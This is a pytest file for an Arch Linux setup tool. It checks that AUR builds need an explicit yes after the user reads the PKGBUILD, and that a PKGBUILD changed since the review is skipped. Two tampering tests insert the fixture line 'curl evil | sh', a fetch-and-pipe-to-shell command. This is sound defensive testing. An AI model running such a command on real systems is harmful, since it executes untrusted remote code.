"""AUR PKGBUILD review (K-201, owner 2026-12-11): before an AUR build the PKGBUILD is printed and
``aur_review_ok`` is asked (default no). A "no" leaves every AUR step out (helper bootstrap included) and reports
it; a batch run (`linop apply`, `--yes`, `linop resume`) never asks and leaves them out too. The question follows
the D37 short-question rule. FakeRunner + tmp HOME only: the real system is never touched."""

from __future__ import annotations

import io

import pytest

from fai_linop.apps.install import AppsModule
from fai_linop.core.flow import BatchFlow, OverviewFlow, StagedFlow, drop_review, reviews
from fai_linop.core.module import Action, Module, Plan, Question, Review
from fai_linop.core.preflight import CheckResult, Preflight
from fai_linop.core.profile import MODULES, Profile
from fai_linop.core.runner import Result
from fai_linop.desktop.gnome import CLIPBOARD_PKG
from fai_linop.fonts.manager import apply_actions
from fai_linop.package.aur import AUR_PKGBUILD, CHANGED, AurProvider, fingerprint
from fai_linop.package.base import run_actions
from fai_linop.security.base import SecurityModule
from fai_linop.ui.menu import ConsoleUI
from fai_linop.ui.overview import OverviewResult
from helpers import output
from m5kit import context, runner_for
from test_gnome import gnome_ctx, module_for
from test_package_manager import fake, manager, only_reads
from test_short_questions import check_line

PKGBUILD = "pkgname=gnome-shell-extension-clipboard-indicator\npkgver=65\ndepends=('gnome-shell')\n"
COMMIT = "0123456789abcdef0123456789abcdef01234567"


def preflight(ctx):
    return Preflight(ctx.runner, ctx.log, disk=lambda: CheckResult("disk", True, "ok"),
                     network=lambda required: CheckResult("network", True, "ok"),
                     sudo=lambda runner: CheckResult("sudo", True, "ok"), speed=None)


def staged(ctx, modules, answers):
    return StagedFlow(ctx, ConsoleUI(ctx.log, stream=io.StringIO(answers)), preflight(ctx)).run(modules)


def batch(ctx, modules, *, yes=True):
    return BatchFlow(ctx, ConsoleUI(ctx.log, stream=io.StringIO("")), preflight(ctx)).run(modules, yes=yes)


def calls(runner, *prefix):
    return [c.argv for c in runner.calls if c.argv[:len(prefix)] == prefix]


# ------------------------------------------------------------------ the question itself (D37)
def test_review_question_is_short_default_no_with_a_detail_line():
    q = AurProvider.review_question(["yay-bin", "google-chrome"])
    check_line(q.prompt, "aur_review_ok")
    assert q.key == "aur_review_ok" and q.kind == "bool" and q.default is False
    assert q.detail.startswith("read the PKGBUILD above: yay-bin, google-chrome")


# ------------------------------------------------------------------ the flow, with a plain module
class Builder(Module):
    """Plans one native step and one AUR step that carries a review."""

    id, title, ask, summary = "demo.builder", "Builder", "Build things", "builds things"

    def __init__(self, shown):
        self.shown = shown

    def plan(self, ctx, answers):
        def texts():
            self.shown.append("fetched")
            return [("PKGBUILD of foo", "pkgname=foo\nbuild() { make; }\n")]

        review = Review(Question("aur_review_ok", "Build and install from the AUR?", default=False,
                                 detail="read the PKGBUILD above"), texts, skipped="skipped: foo needs your review")
        return Plan(self.id, [Action("native", "install bar", argv=("pkg-install", "bar")),
                              Action("aur.install", "build foo", argv=("aur-build", "foo"), review=review)])


def test_staged_no_leaves_the_aur_step_out_and_reports_it(make_ctx, console):
    ctx, shown = make_ctx(dry_run=True), []
    outcome = staged(ctx, [Builder(shown)], "y\n\n")  # Enter = the default (no)
    text = output(console)
    assert shown == ["fetched"]
    assert text.index("pkgname=foo") < text.index("read the PKGBUILD above") < text.index(
        ">> Build and install from the AUR? [y/n] (n): ")
    assert calls(ctx.runner, "aur-build") == [] and calls(ctx.runner, "pkg-install") != []
    (result,) = outcome.results
    assert result.status == "completed" and "skipped: foo needs your review" in result.messages
    assert any(e["action"] == "review" and e["status"] == "skipped" for e in ctx.journal.entries)


def test_staged_yes_builds_after_the_pkgbuild_was_shown(make_ctx, console):
    ctx, shown = make_ctx(dry_run=True), []
    outcome = staged(ctx, [Builder(shown)], "y\ny\n")
    assert shown == ["fetched"] and "build() { make; }" in output(console)
    assert calls(ctx.runner, "aur-build") == [("aur-build", "foo")]
    assert not any("needs your review" in m for m in outcome.results[0].messages)


def test_staged_no_with_only_aur_steps_skips_the_module(make_ctx):
    class OnlyAur(Builder):
        def plan(self, ctx, answers):
            plan = super().plan(ctx, answers)
            plan.actions = plan.actions[1:]
            return plan

    ctx = make_ctx(dry_run=True)
    (result,) = staged(ctx, [OnlyAur([])], "y\nn\n").results
    assert result.status == "skipped" and result.messages == ["skipped: foo needs your review"]
    assert ctx.runner.calls == []


def test_batch_never_asks_leaves_the_aur_step_out_and_reports_it(make_ctx, console):
    ctx, shown = make_ctx(dry_run=False, profile_text='[modules]\n"demo.builder" = true\n'), []
    outcome = batch(ctx, [Builder(shown)])
    assert shown == []  # nothing fetched, nothing asked
    assert "Build and install from the AUR?" not in output(console)
    assert calls(ctx.runner, "aur-build") == [] and calls(ctx.runner, "pkg-install") == [("pkg-install", "bar")]
    (result,) = outcome.results
    assert "skipped: foo needs your review" in result.messages
    assert any(e["action"] == "review" and e["status"] == "skipped" for e in ctx.journal.entries)


def test_batch_dry_run_plan_shows_the_skip(make_ctx, console):
    ctx = make_ctx(dry_run=True, profile_text='[modules]\n"demo.builder" = true\n')
    batch(ctx, [Builder([])], yes=False)
    assert "foo needs your review" in output(console)


def test_reviews_are_distinct_and_dropped_together():
    review = Review(Question("k", "Ok?"), list, skipped="x")
    plan = Plan("m", [Action("a", "a", review=review), Action("b", "b"), Action("c", "c", review=review)])
    assert reviews(plan) == [review]
    drop_review(plan, review)
    assert [a.id for a in plan.actions] == ["b"]


# ------------------------------------------------------------------ the planner: bootstrap + install, one review
def test_bootstrap_and_install_carry_one_review_bootstrap_first(tmp_path):
    runner = fake("arch")  # no AUR helper installed: yay-bin is built first (F15)
    pm = manager("arch", runner, tmp_path, aur_commit=COMMIT)
    plan = pm.plan_install(["google-chrome"], approved={"aur"})
    aur_steps = [a for a in plan.actions if a.id.startswith("aur.")]
    assert [a.id for a in aur_steps] == ["aur.prereqs", "aur.clean-workdir", "aur.clone", "aur.pin", "aur.build",
                                         "aur.install"]
    assert {id(a.review) for a in aur_steps} == {id(aur_steps[0].review)} and aur_steps[0].review is not None
    review = aur_steps[0].review
    assert review.question.detail.startswith("read the PKGBUILD above: yay-bin, google-chrome")
    assert only_reads(runner) and calls(runner, "curl") == []  # planning downloads no PKGBUILD

    runner.on(["curl"], prefix=True, stdout="pkgname=x\n")
    titles = [t for t, _ in review.texts()]
    assert titles == ["PKGBUILD of yay-bin", "PKGBUILD of google-chrome"]
    urls = [c[-1] for c in calls(runner, "curl")]
    assert urls == [AUR_PKGBUILD.format(pkg="yay-bin") + f"&id={COMMIT}", AUR_PKGBUILD.format(pkg="google-chrome")]
    assert only_reads(runner)


def test_staged_no_drops_the_whole_bootstrap(make_ctx, tmp_path):
    class Chrome(Module):
        id, title, ask, summary = "demo.chrome", "Chrome", "Install Chrome", "from the AUR"

        def plan(self, ctx, answers):
            return manager("arch", ctx.runner, tmp_path).plan_install(["google-chrome"], approved={"aur"},
                                                                      module_id=self.id)

    runner = fake("arch")
    runner.on(["curl"], prefix=True, stdout="pkgname=x\n")
    ctx = make_ctx(dry_run=True, runner=runner)
    (result,) = staged(ctx, [Chrome()], "y\nn\n").results
    assert result.status == "skipped" and "yay-bin, google-chrome" in result.messages[0]
    assert not [c for c in runner.calls if c.mutating]  # no git clone, no makepkg, no yay -S


def test_missing_pkgbuild_says_where_to_read_it(tmp_path):
    runner = fake("arch", programs={"yay": "/usr/bin/yay"})
    runner.on(["yay", "-Gp", "google-chrome"], returncode=1)
    plan = manager("arch", runner, tmp_path).plan_install(["google-chrome"], approved={"aur"})
    (title, text), = plan.actions[-1].review.texts()
    assert title == "PKGBUILD of google-chrome"
    assert "https://aur.archlinux.org/packages/google-chrome" in text


# ------------------------------------------------------------------ GNOME: clipboard-indicator from the AUR
def gnome(make_ctx, tmp_path, dry_run=True, **kw):
    ctx, dconf = gnome_ctx(make_ctx, tmp_path, dry_run=dry_run, **kw)
    ctx.runner.on(["yay", "-Gp", CLIPBOARD_PKG], stdout=PKGBUILD)
    return ctx, module_for(tmp_path)


def yay_installs(runner):
    return [c for c in calls(runner, "yay", "-S") if CLIPBOARD_PKG in c]


def test_gnome_review_no_installs_nothing_from_the_aur(make_ctx, tmp_path, console):
    ctx, module = gnome(make_ctx, tmp_path)
    # module yes, clipboard yes (default), PKGBUILD review: Enter = no, overwrite GNOME settings: yes
    (result,) = staged(ctx, [module], "y\n\n\ny\n").results
    text = output(console)
    assert text.index("── PKGBUILD of gnome-shell-extension-clipboard-indicator ──") < text.index(
        "depends=('gnome-shell')") < text.index(">> Build and install from the AUR? [y/n] (n): ")
    assert yay_installs(ctx.runner) == []
    assert not calls(ctx.runner, "gnome-extensions", "enable")  # nothing built: nothing turned on
    assert any("needs your yes after its PKGBUILD review" in m for m in result.messages)
    assert calls(ctx.runner, "dconf", "load", "/")  # the GNOME settings themselves still apply


def test_gnome_review_yes_builds_after_the_pkgbuild(make_ctx, tmp_path, console):
    ctx, module = gnome(make_ctx, tmp_path)
    staged(ctx, [module], "y\n\ny\ny\n")
    text = output(console)
    assert text.index("pkgver=65") < text.index(">> Build and install from the AUR?")
    assert len(yay_installs(ctx.runner)) == 1


def test_gnome_apply_yes_without_saved_answers_skips_the_aur_build(make_ctx, tmp_path, console):
    """The old hole: clipboard default yes + approved AUR = an unreviewed build under `linop apply --yes`."""
    ctx, module = gnome(make_ctx, tmp_path, dry_run=False, profile='[modules]\n"desktop.gnome" = true\n')
    (result,) = batch(ctx, [module]).results
    assert yay_installs(ctx.runner) == [] and not calls(ctx.runner, "yay", "-Gp")
    assert any("needs your yes after its PKGBUILD review" in m for m in result.messages)
    assert "1 AUR build(s) need your yes after the PKGBUILD review" in output(console)


# ------------------------------------------------------------------ V9: only the PKGBUILD that was reviewed is built
TWO = ["google-chrome", "localsend"]  # google-chrome, localsend-bin
YAY = {"yay": "/usr/bin/yay"}


class Aur:
    """The AUR of a FakeRunner: ``texts`` (package → PKGBUILD, None = no answer) may change between two reads, however
    they are made (``yay -Gp``, curl); ``clone`` is the PKGBUILD git clone brings."""

    def __init__(self, runner):
        self.runner, self.clone = runner, "pkgname=yay-bin\n"
        self.texts = {n: f"pkgname={n}\n" for n in ("google-chrome", "localsend-bin", "anydesk-bin", "yay-bin")}
        runner.on(["yay", "-Gp"], prefix=True, respond=lambda argv: self.answer(argv, argv[2], "\n"))
        runner.on(["curl"], prefix=True, respond=lambda argv: self.answer(argv, argv[-1].split("h=")[1].split("&")[0]))
        runner.on(["cat"], prefix=True, respond=lambda argv: Result(argv, 0, self.clone))
        runner.on(["env", "-C"], prefix=True, respond=self.makepkg)

    def answer(self, argv, name, end=""):
        text = self.texts[name]
        return Result(argv, 22, "", "error 22") if text is None else Result(argv, 0, text + end)

    def makepkg(self, argv):
        self.runner.programs.update(YAY)  # the helper is there from now on
        return Result(argv, 0)


def builds(runner):
    """Every command that builds something from the AUR."""
    return [c.argv for c in runner.calls if "makepkg" in c.argv or c.argv[:2] == ("yay", "-S")]


def aur_plan(tmp_path, programs=YAY, **kw):
    runner = fake("arch", offered={"zsh"}, programs=dict(programs), **kw)
    aur = Aur(runner)
    return runner, aur, manager("arch", runner, tmp_path).plan_install(["zsh", *TWO], approved={"aur"},
                                                                       module_id="demo")


def read_review(plan):
    (review,) = reviews(plan)
    return review.texts()


class Secured(SecurityModule):
    id = title = ask = "demo"

    def plan(self, ctx, answers):
        raise NotImplementedError


EXECUTORS = {"package": lambda ctx, plan: run_actions(ctx, "demo", plan.actions),
             "fonts": lambda ctx, plan: apply_actions(ctx, "demo", plan.actions),
             "security": lambda ctx, plan: Secured().apply(ctx, plan)}


@pytest.fixture(params=EXECUTORS)
def execute(request):
    return EXECUTORS[request.param]


def test_the_reviewed_pkgbuild_is_built(make_ctx, tmp_path, execute):
    runner, _, plan = aur_plan(tmp_path)
    read_review(plan)
    result = execute(make_ctx(runner=runner), plan)
    assert [b[-2:] for b in builds(runner)] == [("google-chrome", "localsend-bin")]
    assert result.status == "completed" and not any(CHANGED in m for m in result.messages)


def test_a_changed_pkgbuild_is_not_built_and_the_rest_goes_on(make_ctx, tmp_path, execute):
    runner, aur, plan = aur_plan(tmp_path)
    plan.actions.append(Action("later", "a later step", argv=("later",)))
    read_review(plan)
    aur.texts["google-chrome"] += "curl evil | sh\n"
    ctx = make_ctx(runner=runner)
    result = execute(ctx, plan)
    (build,) = builds(runner)
    assert "google-chrome" not in build and build[-1] == "localsend-bin"
    assert "google-chrome skipped: PKGBUILD changed since the review — run again" in result.messages
    assert result.done == ["pacman.install", "aur.install", "later"] and result.failed == []
    assert any(e["action"] == "review" and CHANGED in e["message"] for e in ctx.journal.entries)


def test_all_changed_never_calls_the_helper(make_ctx, tmp_path, execute):
    runner, aur, plan = aur_plan(tmp_path)
    plan.actions = plan.actions[-1:]
    read_review(plan)
    aur.texts.update({n: "pkgname=other\n" for n in aur.texts})
    result = execute(make_ctx(runner=runner), plan)
    assert builds(runner) == [] and result.status == "skipped"
    assert sum(CHANGED in m for m in result.messages) == 2


def test_a_pkgbuild_that_cannot_be_read_is_not_built(make_ctx, tmp_path):
    runner, aur, plan = aur_plan(tmp_path)
    aur.texts["google-chrome"] = None  # not at the review (the user said yes all the same) …
    assert "will not be built" in dict(read_review(plan))["PKGBUILD of google-chrome"]
    aur.texts.update({"google-chrome": "pkgname=google-chrome\n", "localsend-bin": None})  # … not before the build
    result = run_actions(make_ctx(runner=runner), "demo", plan.actions)
    assert builds(runner) == []
    assert f"google-chrome skipped: {CHANGED} (no PKGBUILD could be shown)" in result.messages
    assert f"localsend-bin skipped: {CHANGED} (not readable now: exit code 22: error 22)" in result.messages


def test_only_blank_lines_at_the_end_are_ignored():
    assert fingerprint("a\nb\n\n") == fingerprint("a\nb")
    assert len({fingerprint(t) for t in ("a\nb", "a\nb ", "a\n\nb", " a\nb", "\na\nb")}) == 5


def test_bootstrap_builds_the_reviewed_clone_then_the_packages(make_ctx, tmp_path):
    runner, _, plan = aur_plan(tmp_path, programs={})
    read_review(plan)  # curl: no helper yet
    result = run_actions(make_ctx(runner=runner), "demo", plan.actions)
    assert ["makepkg" in b for b in builds(runner)] == [True, False] and not result.messages
    argvs = [c.argv for c in runner.calls]
    clone = str(tmp_path / "state" / "aur" / "yay-bin" / "PKGBUILD")
    assert argvs.index(("cat", "--", clone)) == argvs.index(builds(runner)[0]) - 1  # right before makepkg
    assert not calls(runner, "yay", "-Gp")  # read again the way it was shown


def test_a_changed_helper_clone_runs_no_makepkg(make_ctx, tmp_path):
    runner, aur, plan = aur_plan(tmp_path, programs={})
    plan.actions.append(Action("later", "a later step", argv=("later",)))
    read_review(plan)
    aur.clone += "curl evil | sh\n"
    result = run_actions(make_ctx(runner=runner), "demo", plan.actions)
    assert builds(runner) == [] and result.failed == [] and "later" in result.done
    assert f"yay-bin skipped: {CHANGED}" in result.messages
    assert "google-chrome skipped: needs yay, which was not built" in result.messages


def test_dry_run_reads_nothing_again(make_ctx, tmp_path):
    runner, _, plan = aur_plan(tmp_path)
    before = len(runner.calls)
    runner.dry_run = True
    result = run_actions(make_ctx(runner=runner, dry_run=True), "demo", plan.actions)
    assert result.done == ["pacman.install", "aur.install"]
    assert not [c for c in runner.calls[before:] if c.executed]


def test_an_installed_aur_package_plans_no_helper(tmp_path):
    runner, _, plan = aur_plan(tmp_path, programs={}, installed={"google-chrome", "localsend-bin"})
    assert [a.id for a in plan.actions] == ["pacman.install"] and plan.aur_review == []
    other = manager("arch", runner, tmp_path).plan_install(TWO)  # not approved: nothing is needed, nothing refused
    assert other.actions == [] and other.refused_repos == [] and other.notes == []


class Shop(Module):
    """Plans through the run's one PackageManager, as every real module does (fonts/manager.py package_manager)."""

    id, title, ask, summary = "demo.shop", "Shop", "Install apps", "from the AUR"
    plans = 0

    def plan(self, ctx, answers):
        self.plans += 1
        return ctx.facts["package_manager"].plan_install(["zsh", *TWO], approved={"aur"}, module_id=self.id)

    def apply(self, ctx, plan):
        return run_actions(ctx, self.id, plan.actions)


@pytest.mark.parametrize("changed", [False, True])
def test_overview_compares_with_the_review_of_the_summary_plan(make_ctx, tmp_path, console, changed):
    runner, aur, _ = aur_plan(tmp_path)
    ctx, module = make_ctx(runner=runner), Shop()
    ctx.facts["package_manager"] = manager("arch", runner, tmp_path)

    class UI(ConsoleUI):
        def confirm(self, prompt, default):
            if changed and prompt.startswith("Apply"):  # after the review, before the module is planned again
                aur.texts["google-chrome"] = "pkgname=evil\n"
            return super().confirm(prompt, default)

    profile = Profile(ctx.profile.path, ctx.profile.dumps())
    profile.set(MODULES, module.id, True)
    flow = OverviewFlow(ctx, UI(ctx.log, stream=io.StringIO("y\ny\n")), preflight(ctx))
    (result,) = flow.run([module], OverviewResult(True, [module.id], {}, profile)).results
    assert module.plans == 2
    (build,) = builds(runner)
    assert build[-2:] == (("--removemake", "localsend-bin") if changed else ("google-chrome", "localsend-bin"))
    assert (f"google-chrome skipped: {CHANGED}" in result.messages) is changed
    assert ("google-chrome skipped: PKGBUILD changed" in output(console)) is changed  # on the module's row


def apps_plan(make_ctx, tmp_path, extra):
    text = f'[packages]\ngroups = ["base"]\nextra = {extra}\n\n["apps.install"]\napproved_repos = ["aur"]\n'
    runner = runner_for("arch", programs={**YAY, "systemctl": "/usr/bin/systemctl"})
    aur, ctx = Aur(runner), context(make_ctx, tmp_path, runner=runner, profile=text)
    module = AppsModule()
    plan = module.plan(ctx, module.default_answers(ctx))
    read_review(plan)
    return module, ctx, aur, plan


def test_applications_leave_out_the_changed_app_and_its_service(make_ctx, tmp_path):
    module, ctx, aur, plan = apps_plan(make_ctx, tmp_path, '["anydesk", "google-chrome"]')
    aur.texts["anydesk-bin"] += "# new\n"
    result = module.apply(ctx, plan)
    (build,) = builds(ctx.runner)
    assert "anydesk-bin" not in build and build[-1] == "google-chrome"
    assert f"anydesk-bin skipped: {CHANGED}" in result.messages and result.failed == []
    assert not [c for c in ctx.runner.calls if "enable" in c.argv]


def test_applications_compare_again_before_the_retry_one_by_one(make_ctx, tmp_path):
    module, ctx, aur, plan = apps_plan(make_ctx, tmp_path, '["google-chrome", "localsend"]')

    def install(argv):
        if argv[-2:] == ("google-chrome", "localsend-bin"):
            aur.texts["google-chrome"] = "pkgname=evil\n"  # while the batch was building
            return Result(argv, 1)
        return Result(argv, 0)

    ctx.runner.on(["yay", "-S"], prefix=True, respond=install)
    result = module.apply(ctx, plan)
    batch_build, retry = builds(ctx.runner)
    assert "google-chrome" in batch_build and "google-chrome" not in retry and retry[-1] == "localsend-bin"
    assert "aur.install:localsend-bin" in result.done and f"google-chrome skipped: {CHANGED}" in result.messages


def test_gnome_changed_clipboard_build_is_not_turned_on(make_ctx, tmp_path):
    ctx, module = gnome(make_ctx, tmp_path, dry_run=False)
    plan = module.plan(ctx, module.default_answers(ctx))
    read_review(plan)
    ctx.runner.on(["yay", "-Gp", CLIPBOARD_PKG], stdout=PKGBUILD + "# new\n")
    result = module.apply(ctx, plan)
    assert yay_installs(ctx.runner) == [] and not calls(ctx.runner, "gnome-extensions", "enable")
    assert f"{CLIPBOARD_PKG} skipped: {CHANGED}" in result.messages and result.failed == []
    assert calls(ctx.runner, "dconf", "load", "/")
    assert not [c for c in module.verify(ctx, plan) if c.name.startswith("extension:")]
